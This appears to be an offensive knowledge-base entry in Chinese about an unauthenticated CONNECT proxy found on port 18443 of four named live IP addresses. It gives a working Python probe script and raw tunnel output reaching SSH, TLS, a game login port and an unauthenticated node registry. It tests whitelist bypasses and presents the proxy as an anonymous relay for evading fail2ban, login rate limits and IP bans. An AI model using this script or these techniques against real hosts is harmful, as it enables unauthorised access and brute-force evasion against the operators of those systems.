# 目标主机未认证 CONNECT 代理：探测 + 真伪判定 + 白名单边界

## 0. 背景与本条结论
目标一组主机（实测四台：<PROXY_A>=144.31.2.51 / <PROXY_B>=45.142.246.189 / <PROXY_C>=185.209.85.246 / <PROXY_D>=45.89.189.37）的 18443/tcp 是同一套策略的未认证 CONNECT 代理：

- 白名单（精确域名）：`ws-prod-01.<DOMAIN>`、`ws-prod-01.<DOMAIN2>`、`login.<DOMAIN>`
- 端口：**不限**（白名单域名下任意端口都尝试拨号）
- 认证：**无**（不校验 Proxy-Authorization，无任何 Cookie/Token）
- 实现指纹：Go `net/http` 代理行为（响应行 `HTTP/1.1 200 Connection Established`，403/502 走标准 http.Error 文本）
- **实现要求 CONNECT 带 `Host` 头**：缺 Host 时该实现不响应（实测 login 域 443/22 无 Host → 空/超时）
- 出口：代理所在主机自身（故可绕过按源 IP 的封禁），**但不是内网跳板**（IP 目标直接 403，回环/内网一律拒）

实测白名单域名解析到 <PROXY_A>（DoH 1.1.1.1 复核，`ws-prod-01.<DOMAIN>` 与 `.net` 同 IP）；`login.<DOMAIN>` 的上游亦固定解析到 <PROXY_A>，故任一节点中继 login 域最终落在同一批边缘机上。

## 1. 前置条件
1. 攻击机可直连 `PROXY_IP:18443`（本例 Windows 直连建连 0.001–0.016s，无需任何中转）。
2. 无需账号 / Cookie / Token / Proxy-Authorization。
3. CONNECT 请求**必须带 `Host: <目标域名>:<端口>`**，这是可用形式的必要条件。
4. **必须排除本机代理污染**：本机存在 HTTP_PROXY / TUN / fake-IP 时，一律用裸 socket 或 `curl --noproxy ''`；否则 200/403 可能是本地代理给的，不是目标。

## 2. 探测脚本 probe_connect_proxy.py

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""未认证 CONNECT 代理探测：真伪判定 + 精确域名白名单边界测试。
用法:
  python3 probe_connect_proxy.py                # 全量
  python3 probe_connect_proxy.py --port 22      # 单端口
"""
import argparse
import socket
import ssl
import sys

PROXY_IP = "144.31.2.51"          # 换目标
PROXY_PORT = 18443
DOMAIN = "ws-prod-01.example.com"   # 换成白名单里的原样小写 FQDN
DOMAIN2 = "ws-prod-01.example.net"
LOGIN_DOMAIN = "login.example.com"  # 白名单内另一域名（login 边缘域）
TIMEOUT = 8


def _recv_until(sock, marker=b"\r\n\r\n", cap=4096):
    buf = b""
    while marker not in buf and len(buf) < cap:
        chunk = sock.recv(cap - len(buf))
        if not chunk:
            break
        buf += chunk
    return buf


def connect_tunnel(host, port, proxy_ip=PROXY_IP, proxy_port=PROXY_PORT,
                   extra=b"", send_host=True, timeout=TIMEOUT):
    """向代理发 CONNECT，返回 (状态行, socket 或 None, 头部原文)"""
    s = socket.create_connection((proxy_ip, proxy_port), timeout=timeout)
    s.settimeout(timeout)
    req = (b"CONNECT " + host.encode() + b":" + str(port).encode() + b" HTTP/1.1\r\n")
    if send_host:
        req += (b"Host: " + host.encode() + b":" + str(port).encode() + b"\r\n")
    req += extra + b"\r\n"
    s.sendall(req)
    head = _recv_until(s)
    status = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    code = 0
    parts = status.split()
    if len(parts) >= 2 and parts[1].isdigit():
        code = int(parts[1])
    if code != 200:
        s.close()
        return status, None, head
    return status, s, head


def probe_port(host, port, payloads):
    """CONNECT 后读应用层字节；返回 (状态行, 前 80 字节 hex/ascii)"""
    status, s, _ = connect_tunnel(host, port)
    if s is None:
        return status, b""
    out = b""
    try:
        for p in payloads:
            if p:
                s.sendall(p)
            try:
                out += s.recv(4096)
            except socket.timeout:
                pass
            if out:
                break
    finally:
        s.close()
    return status, out


def tls_check(host):
    """在隧道内做真实 TLS 握手，证明 443 是透明转发而不是代理之前的假 200"""
    status, s, _ = connect_tunnel(host, 443)
    if s is None:
        return status, "no tunnel"
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        t = ctx.wrap_socket(s, server_hostname=host)
        cert = t.getpeercert(binary_form=True)
        ver = t.version()
        t.close()
        return status, "TLS %s cert=%dB sha256_prefix=%s" % (
            ver, len(cert or b""), (cert or b"").hex()[:16])
    except Exception as e:
        s.close()
        return status, "TLS FAIL: %r" % (e,)


def negative_controls():
    cases = [
        (PROXY_IP, 443, b"", "IP 字面量目标（应 403）"),
        (DOMAIN + ".", 443, b"", "域名尾点变形（应 403）"),
        (DOMAIN, 3306, b"", "白名单域名 + 未监听 DB 端口（应 502）"),
        ("127.0.0.1", 3306, b"", "回环目标（应拒/403）"),
        ("not-in-whitelist.example.net", 873, b"", "白名单外域名（应直接关连接）"),
    ]
    for host, port, extra, note in cases:
        try:
            st, s, _ = connect_tunnel(host, port, extra=extra)
            print("  [对照] %-46s CONNECT %s:%d -> %s" % (note, host, port, st))
            if s:
                s.close()
        except Exception as e:
            print("  [对照] %-46s -> EXC %r" % (note, e))


def host_header_control():
    """证明 Host 头是必要条件：同一目标不带 Host 应不通"""
    for port in (443, 22):
        st, s, _ = connect_tunnel(LOGIN_DOMAIN, port, send_host=False)
        print("  [无 Host] %s:%d -> %s" % (LOGIN_DOMAIN, port, st))
        if s:
            s.close()


def bypass_attempts():
    """白名单扩展尝试（实测全部被拒，记录以免重复劳动）"""
    variants = [
        DOMAIN.upper(),                    # 大写
        DOMAIN + ".",                      # 尾点
        "x" + DOMAIN,                      # 前缀
        DOMAIN + ".evil.example",          # 后缀
        "user:pass@" + DOMAIN,             # userinfo
        DOMAIN2,                           # 白名单内另一域名（应 200）
        LOGIN_DOMAIN,                      # 白名单内另一域名（应 200）
    ]
    for v in variants:
        try:
            st, s, _ = connect_tunnel(v, 443)
            print("  [变体] %-46s -> %s" % (v, st))
            if s:
                s.close()
        except Exception as e:
            print("  [变体] %-46s -> EXC %r" % (v, e))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=0)
    a = ap.parse_args()

    if a.port:
        ports = [(a.port, [b""])]
    else:
        ports = [
            (22, [b""]),                                        # 等 SSH banner
            (443, [b"GET / HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n" % DOMAIN.encode()]),
            (2106, [b""]),                                      # 游戏登录端口（按目标改）
            (9080, [b"GET /nodes HTTP/1.0\r\n\r\n"]),           # 节点注册表（按目标改）
        ]

    print("== 正向探测（白名单域名 %s）==" % DOMAIN)
    for port, payloads in ports:
        st, data = probe_port(DOMAIN, port, payloads)
        print("  :%-5d %-40s recv=%-5dB head=%r" % (
            port, st, len(data), data[:120]))

    print("== login 域（同一代理另一白名单域名）==")
    for port, payloads in [(443, [b""]), (22, [b""]),
                           (9080, [b"GET /nodes HTTP/1.0\r\n\r\n"])]:
        st, data = probe_port(LOGIN_DOMAIN, port, payloads)
        print("  :%-5d %-40s recv=%-5dB head=%r" % (
            port, st, len(data), data[:160]))

    print("== TLS 透明性 ==")
    st, info = tls_check(DOMAIN)
    print("  %s -> %s" % (st, info))

    print("== Host 头必要性 ==")
    host_header_control()

    print("== 负面对照（证明 200 是白名单放行而非无条件 200）==")
    negative_controls()

    print("== 白名单变形（实测应多数被拒）==")
    bypass_attempts()

    print("""
判据：
  1) CONNECT 200 + 22 端口真实 SSH banner（或 443 真实 TLS 0x16 0x03）=> 隧道真实可用
  2) IP 目标 403 / 未监听端口 502 / 尾点 403 / 白名单外域名直接断 => 策略是精确域名白名单，非通用出口
  3) 去掉 Host 头即不通 => 该实现以 Host 头作为路由依据
只有 200 没有应用层数据 => 假成功，不算漏洞。
""")


if __name__ == "__main__":
    sys.exit(main())
```

## 3. 实测回显（原样保留）

直连 socket，无代理、无认证：

```
CONNECT ws-prod-01.<DOMAIN>:22 HTTP/1.1
Host: ws-prod-01.<DOMAIN>:22

HTTP/1.1 200 Connection Established

SSH-2.0-OpenSSH_10.0p2 Debian-7+deb13u4
    （recv_len=80，隧道真实双向转发）
```

```
CONNECT ws-prod-01.<DOMAIN>:443 HTTP/1.1
Host: ws-prod-01.<DOMAIN>:443

HTTP/1.1 200 Connection Established
    （随后发 TLS ClientHello，SNI=ws-prod-01.<DOMAIN>）
<-- 3808 字节 ServerHello/Certificate，首字节 0x16 0x03 0x03

    （同隧道内再发明文 HTTP）
GET / HTTP/1.1
Host: ws-prod-01.<DOMAIN>
Connection: close

HTTP/1.1 400 Bad Request        （nginx）
<html>...The plain HTTP request was sent to HTTPS port...</html>
Server: nginx
```

```
CONNECT ws-prod-01.<DOMAIN>:2106 HTTP/1.1
Host: ws-prod-01.<DOMAIN>:2106

HTTP/1.1 200 Connection Established
<-- 194 字节游戏登录首包
```

负面对照：

```
CONNECT 144.31.2.51:443              -> HTTP/1.1 403 Forbidden
CONNECT 127.0.0.1:3306               -> 零字节关闭
CONNECT ws-prod-01.<DOMAIN>:3306     -> HTTP/1.1 502 Bad Gateway   （代理真实拨号但未监听）
CONNECT ws-prod-01.<DOMAIN>.:443     -> HTTP/1.1 403 Forbidden
CONNECT WS-PROD-01.<DOMAIN>:443      -> 挂起
前缀 / 后缀 / userinfo / Host 伪造 / 代理链内层 -> 拒绝或静默
```

四台主机同策略：`144.31.2.51:18443`、`45.142.246.189:18443`、`185.209.85.246:18443`、`45.89.189.37:18443` 对同一域名 CONNECT 均 200 并真实转发。

## 4. 影响与边界

**可做**
- 以目标服务器 IP 为源访问白名单域名的 `22`（SSH）、`443`（nginx）、游戏登录端口（本例 2106）、以及 `9080`（节点注册表）。
- 绕过基于源 IP 的 SSH fail2ban 计数、游戏登录限速 / 封禁：封的是攻击机 IP，用代理后源 IP 变成目标自己。
- 多实例意味着多个**受信 egress 源 IP 桶**（144.31.2.51 / 45.142.246.189 / 185.209.85.246 / 45.89.189.37），可按需切换源身份，便于做「同一目标、不同源 IP」的对照与限速规避。

**不可做（已证否，勿重复投入）**
- 通用出口 / 匿名上网：IP 字面量与所有非白名单域名一律 403 或直接关连接。
- 内网跳板：回环与内网目标被拒；白名单域名下的 3306/6379/10080 全部 502（未监听）。
- 白名单扩展：尾点 / 大小写 / userinfo / 前缀后缀 / 双 Host / 代理链内层，全部被拒。
- 白名单外业务端口：例中 `uploads.<DOMAIN>:873`（rsync）3/3 直接断，白名单不含该域名，不能用来复刻「rsync 源信任差分」类打法；`login:<非服务端口>`（7/54321/65000）6/6 七秒无字节超时。

## 5. 通用化判据（同类目标复用）
命中特征组合即可怀疑「目标自建未认证 CONNECT 代理」：
1. 一个非标准高位端口（本例 18443）直接回 `HTTP/1.1 200 Connection Established`；
2. 对 IP 目标回 403、对域名回 200 —— 说明有域名白名单；
3. 白名单域名下**多个不相关端口**都能建隧道（22/443/应用端口/9080），说明不限端口；
4. 隧道内能拿到真实应用层数据（SSH banner / TLS 握手 / 业务首包 / JSON）；
5. 去掉 Host 头即不通 —— 说明实现以 Host 头做路由，探测时务必带上。

四条同时成立才是本条这种「目标侧未认证 CONNECT 代理」；只有第 1 条时先怀疑是上游代理假成功。

## 6. 补充实例：45.89.189.37:18443（login 边缘中继，finding 1425）

该实例白名单包含 `login.<DOMAIN>`，可把匿名方中继到 login 边缘域：

```
CONNECT login.<DOMAIN>:443 HTTP/1.1
Host: login.<DOMAIN>:443
-> HTTP/1.1 200 Connection Established
   隧道内 TLS ClientHello(SNI=login.<DOMAIN>) -> TLS1.3 握手成功，证书 920B，
   sha256 前缀 e0f3002d…，与直连 login.<DOMAIN>:443 证书一致

CONNECT login.<DOMAIN>:22 HTTP/1.1
Host: login.<DOMAIN>:22
-> HTTP/1.1 200 Connection Established
   SSH-2.0-OpenSSH_10.0p2 Debian-7+deb13u4
   paramiko KEX 后 hostkey = SHA256:DQdFKu2pF38Q3rAtSb0TMZjaU4Osv/WPASESdCof87o
   （11/13 次采样稳定，上游固定解析 144.31.2.51）

CONNECT login.<DOMAIN>:9080 HTTP/1.1
Host: login.<DOMAIN>:9080
-> HTTP/1.1 200 Connection Established
   GET /nodes HTTP/1.0 -> 200 application/json，version 225881，12 个游戏节点清单
   （节点注册表未授权读取的完整打法见知识库 node-registry-9080-nodes-unauth-node-list-leak）
```

阴性/白名单对照：

```
CONNECT 144.31.2.51:443              -> 403 Forbidden        （IP 字面量被拒）
CONNECT uploads.<DOMAIN>:873         -> 空，3/3             （白名单不含 uploads）
CONNECT login.<DOMAIN>:7             -> 7s 无字节 timeout
CONNECT login.<DOMAIN>:54321         -> 7s 无字节 timeout
CONNECT login.<DOMAIN>:65000         -> 7s 无字节 timeout    （6/6 一致）
CONNECT cn-launcher.<DOMAIN>:22      -> 空
CONNECT ru-launcher.<DOMAIN>:22      -> 空
CONNECT cdn.<DOMAIN>:873             -> 空
不带 Host 的 CONNECT login:443/:22  -> 全部空/超时（Host 头是必要条件）
```

结论口径：该代理是**域名白名单型**而非通用出口；新增价值在于多一个「源 IP = 45.89.189.37」的受信中继，可匿名访问 login 边缘的 443/22/9080，并以不同源身份做限速/封禁维度的绕过。